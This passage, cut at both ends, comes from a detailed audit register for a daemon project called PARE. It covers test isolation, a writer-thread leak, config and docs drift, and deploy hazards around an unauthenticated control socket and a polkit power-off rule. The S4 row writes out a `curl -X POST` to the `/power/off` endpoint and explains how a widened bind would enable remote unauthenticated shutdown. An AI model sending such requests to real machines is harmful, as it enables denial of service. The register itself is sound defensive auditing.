dead port selects a REAL `McpConsoleSource` whose `start` then waits on `self._ready` forever (A3). MEASURED during this fix phase: that mistake turned a 75-second suite into a 15-minute timeout killed with no output. Only `PARE_WORKERS_YAML_PATH` pointed at an absent file works, because the resolver is deliberately lenient about an unreadable file and answers `None`. The fixture therefore DELETES the endpoint var and sets the registry path. VERIFIED: bare `pytest`, with no environment variable set by hand, now gives **2 failed, 688 passed, 7 skipped in 81.79s** -- the two failures being the pre-existing `pare_frida_mcp` `ModuleNotFoundError`. Pinned by `tests/test_suite_isolation.py`, 3 tests, all verified FAILING first, including a CONTROL (`test_the_isolation_is_not_vacuous`) that fails if `workers.yaml` ever stops naming an endpoint -- without it the main assertion would pass for the wrong reason the moment the registry changed, since the resolver answers `None` for a missing file either way. | `tests/` (no isolation seam) + `pare/tui/app.py:120-138,413`, `workers.yaml:116` | **Medium** |
| Q10 | `tests/test_tui_approval.py:150` asserts `ticks >= expected * 0.7` where `expected = elapsed / _POLLER_INTERVAL`, measured against wall clock (`loop.time()`). MEASURED: it **passed 3/3 run alone** and failed in a full run on a box concurrently running two llama-servers and a reviewer dispatch. So it is a load-sensitive flake, not a defect in the poller. The test's INTENT is right and the comment at `:136-141` argues it well — progress, not mere responsiveness, is the discriminating observation — and it is already a relationship rather than a magic number. The problem is only that 70% of nominal rate is too tight a margin for a shared machine. Do NOT fix by deleting the assertion; it is the one test that would catch a synchronous block in the modal path. Widen the margin or drive the clock instead. Step 4. **FIXED 2026-11-28 in `7aa4137`, and NOT by either lever this row offers.** The assertion is UNCHANGED, because all three ways of weakening it lose the control this row itself says must not be lost. (1) Widening the margin is IMPOSSIBLE at any value: measured at load avg ~20, the idle window holds 39-52 ticks/s while the window spanning the mount collapses to 11-25 (ratio 0.27-0.49), against ratio 0.55 for a deliberate 250 ms block on an idle box -- **the load signal is LARGER than the defect signal**. (2) Self-baselining two pure-idle windows is load-invariant (8/8 at load avg 15) and LOSES THE CONTROL: the blocking wait this test exists to catch, which the original fails 3/3, passes 3/3, because `pilot.pause` waits the block out before measurement starts and Textual's timer then catches up. (3) Max event-loop awakening gap, self-baselined: clean modal windows already show ~30 ms gaps from Textual's own rendering, so clean runs sit at ratio 3.5-4.0 and a blocking mutant at 2.8-4.9 -- **the distributions OVERLAP and no threshold exists**. The detection and the load sensitivity are THE SAME MEASUREMENT (ticks against wall clock across the mount) and cannot be separated. So the quiet box became a CHECKED PRECONDITION: above `0.75 * cpu_count` of 1-minute load the test SKIPS with a reason, which is visible in the summary, instead of FAILING, which is a lie about the code. Verified on one build in three conditions -- clean/quiet 6/6 passed, blocking-wait mutant 3/3 FAILED (control preserved), clean under load 16-17 6/6 skipped and 0 failed. | `tests/test_tui_approval.py:150` | Low |
| Q11 | Four of the five live-ArcticBase tests read `PARE_ARCTICBASE_URL` with default `http://127.0.0.1:2929` (`test_health_arcticbase_live.py:12`, `test_heartbeat_live.py:14`, `test_arcticbase_client_live.py:19`, `test_publish_finding_live.py:15`). The fifth, `tests/test_project_slug_arcticbase.py:26`, reads **`PARE_ARCTIC_BASE_URL`** (extra underscore) with default **`http://127.0.0.1:2929/api`** (extra path). So an operator who points `PARE_ARCTICBASE_URL` at a live ArcticBase gets four of the five live tests aimed at it while the fifth silently keeps testing `127.0.0.1:2929/api` — it either skips against a host that is not there, or worse, passes against a different one. The production variable is `PARE_ARCTICBASE_URL` (`pare/arcticbase.py:42` `_URL_ENV`); the underscore form exists nowhere in product code. Found by synthesis while REFUTING the step-6b reviewer's proposed D6 (that candidate was refuted and the number is RETIRED, not a row — see the D-class ID NOTE): `QUICKSTART.md:161` names both names and the `2929` default, and is ACCURATE as a description of the suite — the doc is right and the suite is inconsistent. Step 6b/synthesis. | `tests/test_project_slug_arcticbase.py:26` (vs the other four `*_live` files) | Low |
| Q12 | **EVERY `pare-cli` LAUNCH OUTSIDE A PROJECT PERMANENTLY ADDS A WRITER THREAD, AN SQLITE CONNECTION AND A DB FILE TO THE LONG-LIVED DAEMON, AND NOTHING EVER EVICTS THEM.** Outside a project the capture db is keyed per CHANNEL, not per root: `agent_core/capture/project.py:19` is `fallback = Path(xdg_state).resolve() / "captures" / f"{channel_id}.db"` returning `(fallback, False)` (`:20`). `pare/cli.py:36-45` mints a fresh channel per launch — `return datetime.now().strftime("cli-%Y%m%d-%H%M%S")`, passed at `:50` — so each launch resolves to a NEW `db_path`. `CaptureStoreManager.resolve` opens it (`pare/capture_store.py:64` `store = CaptureStore.open(db_path)`) and caches it at `:73` `self._cache[db_path] = store`; **the cache has no eviction, no ceiling and no TTL** — `_cache` is written only at `:73` and cleared only in `close_all` (`:130`), which runs once, at daemon shutdown (`pare/agent.py:386`). Each disk-backed store is not a bare handle: `agent_core/capture/store.py:78-79` is `if db_path is not None: self._start_writer_thread()`, and `:81-85` starts a `threading.Thread(target=self._writer_loop, name="capture-store-writer", daemon=True)` with its own sqlite connection opened on that thread. **MEASURED, with a control (synthesis, 2026-11-26):** a manager given 20 launches from a marker-less cwd under the `$HOME` ceiling → **20 cache entries, 20 `capture-store-writer` threads, 20 db files, 20 distinct db paths**. Control, which is what makes the growth attributable rather than assumed: the SAME channel resolved twice returns the identical object (`s1 is s2` → True) and grows the cache by exactly 1 — so the cache is correct and the growth is driven entirely by `channel_id` uniqueness, not by a caching defect. Inside a project there is NO growth: every channel sharing a root collapses to one `db_path` (`project.py:18` returns `d / marker / "capture.db"`), hence one store. **REACHABILITY, stated precisely:** repeated `pare-cli` launches from a directory with no `.pare` marker anywhere up to `$HOME`, against a daemon with `Restart=always` (`deploy/systemd/pare-daemon.service:35`) whose lifetime is therefore long. Threads are idle (blocked in `queue.SimpleQueue.get`), so the cost is fds, memory and db files rather than CPU. **RULE 19 CHECKED AND DOES NOT COVER IT:** `project.py:9-10` documents the per-launch PATH — "Fall back to a per-launch path under xdg_state keyed by channel_id" — a deliberate, stated choice. Nothing anywhere states that the daemon then RETAINS a live thread and connection for every launch it has ever served. The documented decision is about where the file goes; the undocumented consequence is unbounded retention. Same shape as X8: the stated rationale covers a narrower thing than the gap. **WHY THE EARLIER PASS DID NOT SEE IT, stated rather than implied:** `pare/capture_store.py` was already fully adjudicated (43 leads, 0 confirmed — `findings.md:1846-1858`), and that pass cleared `:73` as a "single synchronous-path write with no interleaving." That is CORRECT and it answers a different question: it asked whether concurrent tasks interleave, not whether entries are ever released. Resource lifecycle is a different axis from async interleaving, which is why a clean file re-opened on a new one. FIX SHAPE (stop the clock): do not hand-tune a cache size — assert the relationship, e.g. a test that resolves N distinct channels outside a project and asserts the live `capture-store-writer` thread count does not grow with N, so the next regression fails a test rather than accumulating silently. Step 3c; found by synthesis while measuring the reviewer's F1. **PARTIALLY FIXED 2026-11-28 in `2ea36b7`: the LIVE resources are bounded, the db FILES are not.** Non-project stores now have a ceiling with LRU eviction and the evicted store is closed. Re-measured with the row's own experiment: 20 launches give **8 cache entries and 8 writer threads** where they gave 20, and the row's control still holds -- the same channel resolved twice returns the identical object and grows the cache by 0. Project stores are EXEMPT and never evicted: they hold the advisory flock that makes a second daemon fail loudly, and every channel under one root collapses to one `db_path` anyway; a test pins that a project store survives 40 intervening resolves. **THE FIX INTRODUCED A HAZARD AND IT IS PINNED BY ITS OWN TEST:** `write_async` raised "write_async before resolve" on a cache miss, so eviction would have turned a leak into a LOST WRITE for the legitimate sequence resolve-then-serve-others-then-write. Evicted paths are remembered and reopened; a path never resolved still raises; both halves are tested. `CaptureStore.close()` drains the writer queue before closing the connection (`agent_core/capture/store.py:259-268`), so enqueued rows survive eviction. Insertion order is LRU rather than open order, since `resolve` re-inserts on a cache HIT. The test asserts the RELATIONSHIP this row prescribed -- writer-thread count must not grow with N, measured against a count taken BEFORE the loop so another test's threads cannot decide it -- not the ceiling constant. **STILL OPEN: 20 launches still leave 20 db FILES**, because closing a store does not unlink its database; filed as Q13 rather than smuggled into this fix. | `pare/capture_store.py:73` (+ `:64`, `:127-130`) with `agent_core/capture/project.py:19-20`, `agent_core/capture/store.py:78-85`, `pare/cli.py:36-50` | Low |
| Q13 | **Per-launch capture db FILES accumulate on disk with no retention policy.** Residue of Q12, split out rather than folded in. Outside a project each `pare-cli` launch resolves to `xdg_state/captures/<channel_id>.db` (`agent_core/capture/project.py:19`), and Q12's fix bounds the LIVE resources -- threads, connections, fds -- by closing evicted stores, but closing a store does not unlink its database. MEASURED after Q12's fix: 20 launches from a marker-less cwd leave **8 cache entries, 8 writer threads, and 20 db files**. The per-launch PATH is a documented, deliberate decision (`project.py:9-10`); what is undocumented is that nothing ever removes the files. Cost is disk and directory growth on a long-lived daemon, not fds or memory, which is why it is separated from Q12 and rated lower. FIX SHAPE: a retention policy (age or count based) applied to the non-project captures directory, or unlink-on-evict for stores that were never written to -- NOT unlink-on-evict unconditionally, since a channel's captures are the thing `/snapshot` exists to read back and a reattaching operator may still want them. Needs an owner decision on retention semantics before implementation. Filed 2026-11-28 by synthesis while fixing Q12. | `agent_core/capture/project.py:19` + `pare/capture_store.py` `_evict_non_project_overflow` | Low |

## D — config and docs drift

ID NOTE (resolved 2026-11-25): two different D-class findings were both
numbered D1 — the dispatch-45 `config.py` model pin (recorded as "First
D-class finding" in `docs/audit/qwen/verified/established_context.md`, which
is the canonical ledger and the source `carry_context.md` propagates to
reviewers) and the `.env.example` key gap carried here as a PENDING candidate
from `notes.md`. The dispatch-confirmed finding keeps **D1**; the pending
candidate is renumbered **D2** and stays pending for the p6 analytical pass
(dispatch 52), which owns the config surface.

ID NOTE (step 8 numbering pass, 2026-11-26): **D6 is deliberately vacant — it
was filed and then REFUTED, and the number is retired rather than reused.** The
reviewer filed `QUICKSTART.md:161` [Medium] for naming `PARE_ARCTIC_BASE_URL`
and a `127.0.0.1:2929` default absent from product code. Both halves are true
about product code and the finding is still wrong: `:155` heads the section
"Two things look like a broken install but are not", and the sentence is about
the TEST SUITE. MEASURED: `tests/test_project_slug_arcticbase.py:26` does read
`PARE_ARCTIC_BASE_URL` with default `http://127.0.0.1:2929/api`, so the document
correctly names the variables the tests consult. Reasoning in
`step6b_operator_docs.1.verified.md:40-50`. **A refuted number is never reused**
— reuse would make every earlier reference to it ambiguous — so the D sequence
reads 1-5, 7, 8 and the next D-class finding is D9.

| # | Finding | Severity |
|---|---|---|
| D1 | The `model` default pins the literal `"Qwen3.6-35B-A3B-UD-IQ4_NL_XL"` (`pare/config.py:30`), which must agree with whatever the inference manager has loaded on the egpu slot, and the comment at `:24-29` records that it ALREADY ROTTED ONCE (`gemma-4-26b-a4b` → `Qwen3.6-35B-A3B`, 2026-10-04). This is the rotting-literal class: correct today only because external state happens to match. LOW, not the subagent's Medium, whose argument was that the mismatch is "loud but not self-diagnosing" — DISPROVED by a live probe of the manager with a not-loaded id, which returned HTTP 409 and `{"type":"model_not_loaded","message":"model '...' not loaded on any slot (loaded: main='Qwen3.8-27B-UD-Q6_K', egpu='Qwen3.6-35B-A3B-UD-IQ4_NL_XL'); POST /swap to load it, or request the model that is already loaded"}` — it names the requested model, every loaded model per slot, AND the remedy, on the first request. With `PARE_MODEL` overriding the default (measured), what remains is a maintenance liability, not a reachable defect. FIX SHAPE: derive the value or drop the default — do NOT correct the literal to today's value, which only resets the clock. First D-class finding. Dispatch 45. | `pare/config.py:24-29,30` | Low |
| D2 | **FINALIZED by dispatch 52.** `.env.example` documents 15 of the 23 `PARE_*` keys the loader actually reads. `PAREConfig` subclasses `BaseConfig` (pare/config.py:16) and agent_core's generic loader reads EVERY dataclass field by prefix (agent_core/config.py:93–94: `env_name = f"{prefix}{f.name.upper()}"`), so all 23 `fields(PAREConfig)` names are live env vars (derived by running the field iteration against `pare.config.PAREConfig` and diffing against .env.example, not copied). The eight undocumented: `PARE_ARCTICBASE_URL`, `PARE_AUDIT_DIR`, `PARE_CONTEXT_WINDOW_TOKENS`, `PARE_ENABLE_APK_RE_AGENTS`, `PARE_MANAGER_TOKEN`, `PARE_PROJECT_MARKER`, `PARE_SOCKET_PATH` (commented only, .env.example:12), `PARE_WORKERS_YAML_PATH`. Two are load-bearing: **PARE_ARCTICBASE_URL** — pare/config.py:44–48 documents its own failure mode (empty means "not configured" and the daemon "publishes nothing rather than defaulting to localhost"); an operator configuring from .env.example lands in exactly that void with no line to find. **PARE_MANAGER_TOKEN** — agent_core/config.py:47, :98–102 (empty coerced to None = no Authorization header); attached to every manager call (agent_core/runtime.py:105, :109); supplied only by the host-only drop-in `pare-daemon.service.d/manager-token.conf` → `~/.config/llama/token.env`, which is not in the repo. Corroboration: the live daemon's environment (/proc/1560/environ, checked 2026-11-15) sets exactly two PARE_* keys — the two this deployment depends on are the two .env.example does not document. Source: notes.md D-candidate (record only, .env.example not edited). | `.env.example` (15 of 23 keys); `pare/config.py:30-48`; `agent_core/config.py:93-95` | Low |
| D3 | `.env.example:5` ships `PARE_MODEL=Qwen3.5-35B-A3B-Q4_K_M`, which is the SUPERSEDED `BaseConfig` default (`agent_core/config.py:31`), while the effective PARE default is `pare/config.py:30` `model: str = "Qwen3.6-35B-A3B-UD-IQ4_NL_XL"` (the subclass shadows the parent; the `:24-29` comment records the 2026-10-04 slot move and says the value must match the slot or the manager answers 409). **Stale, not deliberate, and PROVEN so:** `git show 41f8fa8:pare/config.py` at `41f8fa8` (2026-05-16, "finalize .env.example") shows `PAREConfig` carrying ONLY `apk_re_agents_url` — there was no `model` field, so the effective default came from `BaseConfig` and `.env.example:5` matched it EXACTLY when written. **This is the rotting-literal class (W7/W8/W9) with a THIRD mechanism:** not a wrong mechanism (W7), not a line number broken by another repo (W8/W9), but a VALUE that was correct until a subclass shadowed the field it mirrored. Nothing in either file can detect it. Dormant today because `.env.example` is never read (S2) — see the fix-order note there. Dispatch 52. | `.env.example:5` (vs `pare/config.py:30`, `agent_core/config.py:31`) | Low |
| D4 | `.env.example:7` reads `# PAL vault (read-only) and collection ID.` over `PARE_VAULT_PATH=/home/edible/pal-vault-prod` (`:8`). The "read-only" claim is false: `agent_core/runtime.py:90-102` roots `ProfileManager`, `WisdomManager`, `LearningManager`, `AllowlistManager` AND `ChannelStore` at `config.vault_path`, and all of them write — the per-channel `history.jsonl` append cited in W6 lands there. The repo's own `QUICKSTART.md:69-70` contradicts the comment directly: "`PARE_VAULT_PATH` is PARE's own state directory (profile/wisdom/channels), **not** where it reads PAL's research." Two defects in one line: the comment is wrong AND the value is dead — **measured: `/home/edible/pal-vault-prod` does not exist**, and PARE's live vault is the `BaseConfig` default `/home/edible/vault` because the installed unit sets no `PARE_VAULT_PATH`. Dormant today because `.env.example` is never read (S2). Whether the managers would create the missing path or raise is NOT VERIFIED — agent_core's manager constructors were not read. Dispatch 52. | `.env.example:7-8` (vs `agent_core/runtime.py:90-102`, `QUICKSTART.md:69-70`) | Low |
| D5 | `DEPLOY.md:28-29` tells the operator to verify the installed unit by running `systemctl --user show -p FragmentPath --value pare-daemon` and `diff`-ing that against `deploy/systemd/pare-daemon.service`. **MEASURED against live systemd: `FragmentPath` returns the main unit file ONLY; drop-ins come back under a separate property, `DropInPaths`.** On this host `FragmentPath=/home/edible/.config/systemd/user/pare-daemon.service` and `DropInPaths=/home/edible/.config/systemd/user/pare-daemon.service.d/manager-token.conf`. The installed unit IS byte-identical to the repo unit (`diff -u` exit 0), so **the documented check PASSES today — while the only real difference between repo and host, the token drop-in of S1, is invisible to it.** A verification step that reassures while missing the delta is worse than no step: this is the same shape as `sweep_rejects.py`, the audit instrument that could not see the class it existed to measure. FIX: add `-p DropInPaths` (or instruct a `systemctl --user cat`, which shows the unit plus every drop-in) so the check covers what actually differs. Dispatch step 6b; `FragmentPath`/`DropInPaths` behaviour verified live by synthesis. **FIXED 2026-11-27 in `32d26bc` (medium round 5).** Re-verified live before fixing, and the row's claim still held exactly: `diff "$(systemctl --user show -p FragmentPath --value pare-daemon)" deploy/systemd/pare-daemon.service` exits **0**, while `DropInPaths` returns `.../pare-daemon.service.d/manager-token.conf` -- the check passes and is blind to the only real delta. `DEPLOY.md` now leads with `systemctl --user cat pare-daemon`, which prints the unit AND every drop-in each under its own path comment (verified), keeps the `diff` for the main unit, and adds an explicit `show -p DropInPaths`. The comment states WHY rather than just what, so the next person does not re-simplify it back to `FragmentPath`. | `DEPLOY.md:28-29` | **Medium** |
| D7 | No operator-facing document states that ArcticBase is SILENTLY DISABLED when unconfigured. The policy is real and deliberate — `pare/config.py:44-48` says "Empty means 'not configured', and the daemon publishes nothing rather than defaulting to localhost — a default that is right for one deployment and wrong for every other one sends findings into a void that looks like success" — and the only place an operator can learn it is CLI output: `pare/commands/health.py:55-56` returns "arcticbase: not configured (set PARE_ARCTICBASE_URL) — publishing is off; nothing was probed". A case-insensitive grep across `README.md`, `ARCHITECTURE.md`, `QUICKSTART.md`, `DEPLOY.md`, `deploy/arcticbase/README.md` and `docs/*.md` for the policy finds NOTHING. So a deployment that omits the key gets a working daemon that publishes no findings, with no startup error and no log line — the exact "void that looks like success" the code comment warns about, undocumented. Pairs with D8. Dispatch step 6b (the reviewer's health.py quote was a paraphrase; the verbatim text is above). | `README.md`, `ARCHITECTURE.md`, `QUICKSTART.md`, `DEPLOY.md`, `deploy/arcticbase/README.md` (absence) | Low |
| D8 | `QUICKSTART.md:61-67`'s "Minimum to set" table lists only `PARE_INFERENCE_URL`, `PARE_MODEL` and `PARE_COLLECTION_ID`. It omits `PARE_ARCTICBASE_URL`, whose default is the empty string (`pare/config.py:48` `arcticbase_url: str = ""`) and which therefore disables publishing entirely with no startup error (see D7). On a fresh host that is the likelier wrong default than any of the three listed: the three fail loudly or near-loudly per request, while this one fails as silence. SUBSUMED BY S2 FOR FIX PURPOSES — the section the table lives in is inert, since nothing reads `.env` — but the table is wrong independently of the mechanism being broken, so fixing S2 without fixing the table carries the defect forward. Dispatch step 6b. | `QUICKSTART.md:61-67` | Low |

## S — startup, deploy and host

| # | Finding | Where | Severity |
|---|---|---|---|
| S1 | The manager token reaches the daemon ONLY through a host-only drop-in that is not in the repo and is documented nowhere in it. `deploy/systemd/pare-daemon.service` supplies exactly two env lines — `:32` `Environment=PARE_ARCTICBASE_URL=http://100.82.222.92:2929` and `:34` `Environment=PYTHONUNBUFFERED=1` — and a repo-wide grep for `EnvironmentFile|token\.env|MANAGER_TOKEN` finds no `.service` supplying a token (hits only under `docs/`). The live host adds `~/.config/systemd/user/pare-daemon.service.d/manager-token.conf`, whose entire content is `[Service]` / `EnvironmentFile=/home/edible/.config/llama/token.env`. The token is consumed at `agent_core/config.py:47` (`manager_token`, `repr=False`), coerced from empty to None at `:98-102`, and attached to every manager call at `agent_core/runtime.py:105` and `:109`. An operator deploying from the repo alone gets `manager_token=None` and no `Authorization` header. **Null results recorded alongside:** the installed unit is BYTE-IDENTICAL to the repo unit (`diff -u` exit 0), and `token.env` is mode **0600** with three keys — both correct, neither a finding. First S-class finding of the audit. Dispatch 52. | `deploy/systemd/pare-daemon.service:32,34`; host `pare-daemon.service.d/manager-token.conf` | Low |
| S2 | **THE DOCUMENTED `.env` PATH IS DEAD — nothing reads `.env`.** A repo-wide grep over `*.py`/`*.toml`/`*.cfg`/`*.service`/`*.sh` for `dotenv|load_env|read_env|\.env\b` returns ZERO hits outside `docs/audit/`. `python-dotenv 1.2.4` IS installed but only as a transitive dep of `pydantic_settings`/`mcp`/`uvicorn`/`magika` — nothing in PARE or installed `agent_core` imports it, so its presence in the venv would mislead anyone checking only that. The loader reads the PROCESS environment and nothing else (`agent_core/config.py:93-95`). Meanwhile `QUICKSTART.md:56-58`, under a section titled "## 3. Configure", instructs `cp .env.example .env` / `$EDITOR .env`, and `:61-67` gives a "Minimum to set" table naming `PARE_INFERENCE_URL`, `PARE_MODEL` and `PARE_COLLECTION_ID`. **Nothing between §3 and §4 exports it** — §4 (`:77-82`) is `source .venv/bin/activate` then `python -m pare`; no `set -a`, no `source .env`, no `--env-file`. **And nothing logs the effective config:** the only startup log on this path is `agent_core/daemon.py:76` `"agent %s listening on %s"`, which is exactly the success line `QUICKSTART.md:84` tells the operator to expect. So an operator who follows the documented steps sees the documented success and is silently on defaults. **RAISED from the reviewer's Low to Medium by synthesis:** two of the three minimum keys fail loudly per request (connection refused; 409 per `pare/config.py:25-26`) but `PARE_COLLECTION_ID` fails SILENTLY — RAG returns nothing, which reads as "the vault has no answer" — and this finding subsumes D2's framing, because the problem is not that 8 of 23 keys are undocumented but that the 15 documented ones are inert too. Not High: no security impact, no data loss, live deployment unaffected. **FIX ORDER IS FORCED — S2 currently MASKS D3 AND D4.** `.env.example` is never read, so D3's wrong model value and D4's wrong vault path have no effect today; adding a dotenv loader makes both live in the same commit. Correct `.env.example`'s CONTENTS first, or resolve S2 by deleting the documented path rather than implementing it. Dispatch 52. **FIXED 2026-11-27 in `32d26bc` (medium round 5) BY DELETING THE DOCUMENTED PATH, which is the owner's decision of the two this row offers.** Chosen over adding a loader for two reasons: a loader would live in `agent_core/config.py`, outside this repo's scope, and it would make D3's and D4's wrong values LIVE in the same commit, which this row's forced fix order warns about. Deleting the path leaves them inert. Re-verified independently first: `config.py` reads `os.environ` only, and a repo-wide grep for `dotenv|load_env|read_env|\.env\b` over `*.py`/`*.toml`/`*.service`/`*.sh` returns nothing outside `docs/audit/`. **THE DEAD INSTRUCTION WAS IN TWO PLACES, NOT ONE --** this row names `QUICKSTART.md:56-58`, but `.env.example`'s own line 1 read "Copy to .env and edit for your host", so fixing only QUICKSTART would have left the file telling the operator to do the thing that does nothing. QUICKSTART section 3 now states that configuration comes from the process environment and nowhere else, says explicitly that a `.env` will be read by nobody and that no error follows because every setting has a default, and gives `export` / `set -a; . ./file; set +a` / the systemd unit as the three real mechanisms. `.env.example` keeps its value as a list of variable NAMES but its header now says nothing reads it, that `cp .env.example .env` has no effect, and -- stopping the clock on D3/D4 rather than correcting them -- that the values are illustrative and some are stale, pointing at `pare/config.py` for authoritative defaults. D3 and D4 remain OPEN and are now inert rather than masked. | `QUICKSTART.md:56-58,61-67,77-84`; `.env.example:1`; `agent_core/config.py:93-95` | **Medium** |
| S3 | **THE DAEMON'S CONTROL PLANE HAS NO ACCESS CONTROL OF ITS OWN, AND THE ONLY BARRIER ON THE DEFAULT PATH IS A DIRECTORY MODE PARE NEITHER SETS NOR ASSERTS.** `agent_core/daemon.py:62-67` binds the unix socket with `asyncio.start_unix_server(...)` and **never chmods it**; `:52` creates its parent with `socket_path.parent.mkdir(parents=True, exist_ok=True)` and **no mode**; the unit (`deploy/systemd/pare-daemon.service`, 39 lines) sets no `UMask=`; and `_handle_connection` (`:84-157`) performs **no peer-credential check** — no `SO_PEERCRED`, no token, nothing between `accept()` and `decode_message`. So the socket's mode is whatever the daemon's umask makes it. MEASURED, not predicted — the audited host, re-measured at filing: `srwxrwxr-x 775 edible:edible /run/user/1000/pare.sock`, inside `drwx------ 700 edible:edible /run/user/1000`. **AND `connect(2)` ON AN AF_UNIX SOCKET REQUIRES *WRITE* PERMISSION ON THE INODE** — measured with a 5-case local experiment (owner-only `0400` → `PermissionError: Permission denied (errno 13)`; `0600`, `0755`, `0775` → CONNECTED; `0000` → EACCES). At `0775` that makes the socket reachable by the daemon user's **primary group**, not by "other" (`r-x`, no `w`). **ON THE DEFAULT PATH THE EXPOSURE IS NIL, and that must be said so nobody reads this as live:** `/run/user/1000` is `0700` and `getent group edible` is `edible:x:1000:` — empty. Two independent barriers, and **neither is PARE's**: the directory is created and owned by systemd-logind. **THE EXPOSURE IS CONDITIONAL ON A SETTING THE DOCS PRESENT AS A CONNECTIVITY KNOB.** `PARE_SOCKET_PATH` moves the socket anywhere — VERIFIED live: `PARE_SOCKET_PATH=/tmp/zzz/pare.sock` yields `cfg.socket_path = /tmp/zzz/pare.sock` through `load_config(PAREConfig, 'pare')` (`agent_core/config.py:32`, `:58` `_coerce(Path, raw)`, `:111-112`), with no constraint on the value. `QUICKSTART.md:173` is the only place it appears — "confirm the socket path matches (`PARE_SOCKET_PATH`)" — a troubleshooting hint with no caveat. MEASURED by replaying `daemon.py:52` and `:62-67` verbatim against a `0755` parent: **socket `srwxrwxr-x` (`0775`) in an auto-created dir `drwxrwxr-x` (`0775`)** — so a socket outside `$XDG_RUNTIME_DIR` hands every member of the daemon user's primary group an unauthenticated channel for `ChatMessage`/`CommandMessage`, i.e. model prompts, slash commands and gated tool dispatch through the approval channel. **SAME-USER REACH IS NOT PART OF THIS FINDING:** a process already running as the operator can read `~/.config/llama/token.env` (`0600`) and rewrite `workers.yaml`, so there is no boundary there to cross and none could be added with a secret those processes can also read. **SECOND, INDEPENDENT HAZARD IN THE SAME THREE LINES:** `daemon.py:53-54` is `if socket_path.exists(): socket_path.unlink()` — MEASURED deleting a `0600` regular file. A mistyped `PARE_SOCKET_PATH` deletes whatever is at that path on daemon start. NO TEST PINS ANY OF THIS: no assertion on the socket's mode exists in `tests/` (`tests/test_daemon_lifecycle.py`'s `chmod` calls at `:240/:248/:266` are the spawn-lock's directory, not the socket). FIX SHAPE: `chmod` the socket at bind (`0600` keeps it connectable by the owner only — measured), or set `UMask=0077` in the unit, and state in `QUICKSTART.md` beside `PARE_SOCKET_PATH` that the default location is load-bearing. **CLASSIFIED S, NOT X**, deliberately: the register's X rows are all "untrusted data reaches a sink", and this is host/deploy posture on a control plane — the same reasoning that put S1's token handling in S. Severity **Medium**, not High: it is nil on the default path, needs a non-default env var AND a second account in the daemon user's primary group, and the audited host's group is empty. Step 7c-i. **THE REVIEWER FILED THIS AS THREE ROWS AND ITS LEAD ROW IS REFUTED AS FILED:** F1 [Medium] asserted the socket "default[s] to `0666 & ~umask`. On a typical system (umask 022), the socket is created as mode 0644 — world-readable and world-writable" — measured `0775` not `0644`; `0644` is not world-writable; and a `0644` socket is connectable by NOBODY but the owner, so the reviewer's own predicted number disproves the conclusion it was offered for. Its F2 (no validation on `PARE_SOCKET_PATH`) is correct in substance, named `/dev/log` without noticing the `unlink`, and closed on a non-sequitur about the capture store, which the socket path does not touch; re-filed here. Its F3 ("no document states the trust boundary") is the admissible D7 class but vacuous standing alone, so it is folded into the fix shape above rather than filed. **PARTIALLY FIXED 2026-11-27 in `32d26bc` (medium round 5); THE REST IS ESCALATED AND NOT DONE.** Every measurement re-confirmed live first: socket `srwxrwxr-x` (0775), `/run/user/1000` `drwx------` (0700), `getent group edible` -> `edible:x:1000:` with NO members, and no `UMask=` in the unit. DONE, both inside this repo: `UMask=0077` added to `deploy/systemd/pare-daemon.service` (`systemd-analyze --user verify` exits 0 and raises no complaint about the directive), and `QUICKSTART.md` gains a real section on `PARE_SOCKET_PATH` instead of the bare troubleshooting hint -- stating that the control plane has no authentication, that the DEFAULT LOCATION is what protects it, and that the daemon **unlinks whatever already exists at that path on startup** so a mistyped value deletes that file. **NOT DONE, and deliberately: the `chmod` at bind and the `unlink` guard are in `agent_core/daemon.py`, which this phase does not change.** So `UMask=0077` covers the SYSTEMD-STARTED daemon only; a daemon started by hand as QUICKSTART section 4 instructs uses the shell's umask and is NOT protected -- said in the unit's own comment so the partial coverage is not mistaken for full. **UNVERIFIED IN PLACE:** the directive is syntactically valid but the resulting socket mode was NOT confirmed, because that needs a restart of the operator's running daemon. This row's `QUICKSTART.md:173` citation is also stale -- the `PARE_SOCKET_PATH` mention is at `:197`. | `agent_core/daemon.py:52`, `:53-54`, `:62-67`, `:84-157` (+ `agent_core/config.py:32,58,111-112`; `deploy/systemd/pare-daemon.service`; `QUICKSTART.md:173`) | Medium |
| S4 | **THE POLKIT RULE'S SAFETY PREMISE IS A HUMAN-VIGILANCE REQUIREMENT WITH FOUR UNSYNCHRONISED COPIES, AND THE SUITE STRUCTURALLY CANNOT CATCH THE REGRESSION THE RULE FILE WARNS ABOUT.** `deploy/polkit/50-pare-poweroff.rules:22-27` states its own argument under "THE REACHABILITY ARGUMENT THIS RESTS ON" — "The status server binds 127.0.0.1:8080 … and it refuses cross-origin POSTs … If either of those ever changes, this rule becomes remote unauthenticated power-off — re-read both before widening the bind or relaxing the origin check." **EVERY PREMISE IT ASSERTS IS TRUE TODAY — verified, all ten, and that is the result; the defect is that nothing enforces them.** The same fact exists in FOUR independent copies that must agree and are never compared: (1) `bench/systemd/pare-bench-status.service:27-28` `--bind 127.0.0.1 --port 8080`; (2) `bench/status_server.py:539` `ALLOWED_ORIGIN = "http://127.0.0.1:8080"`, a module literal with no relation to `main()`'s `--bind`/`--port` (`:639-640`); (3) `tests/test_bench_status.py:415` `h.headers = {"Origin": "http://127.0.0.1:8080"}`, a third hardcoded copy; (4) the rule file's prose premise. MEASURED: **no test reads the unit file, none pins `--bind`, and `grep -rln polkit tests/` returns nothing.** So `test_a_same_origin_post_powers_off` (`:412`) passes unchanged if the unit is edited to `--bind 0.0.0.0`, because the test supplies the `Origin` header itself — the suite cannot distinguish a loopback deployment from a wide one, which is exactly the change the rule file names as the one that turns this into remote power-off. **AND THE TWO HALVES OF THE DEFENCE ARE MUTUALLY LOAD-BEARING, WHICH IS WHERE THE REVIEWER WENT WRONG IN THE REASSURING DIRECTION.** `_origin_is_same_site` (`:560`) is `return origin is None or origin == ALLOWED_ORIGIN`, and the docstring justifies the `None` arm at `:556-558`: "A missing Origin is accepted because a same-origin `fetch` from this page may omit it, and because curl-from-the-Pi is the operator, who can run `systemctl poweroff` anyway." That justification holds **only while the bind is loopback**. Widen it and `curl -X POST http://<pi>:8080/power/off` from anywhere sends no `Origin`, takes the `origin is None` arm, and halts the machine — unauthenticated and remote. The reviewer's Q3 analysis of exactly this case concluded the opposite: "a remote attacker on the network could POST to the endpoint, but their browser would send `Origin: http://<attacker-site>`, which would be rejected" — an attacker does not need a browser, and that sub-claim is REFUTED although the dispatch's overall "none" verdict was otherwise sound. **NO LIVE EXPOSURE TODAY**, and that must be stated so nobody reads this as open: the unit binds loopback (`:27-28`, read), the origin check is correct, 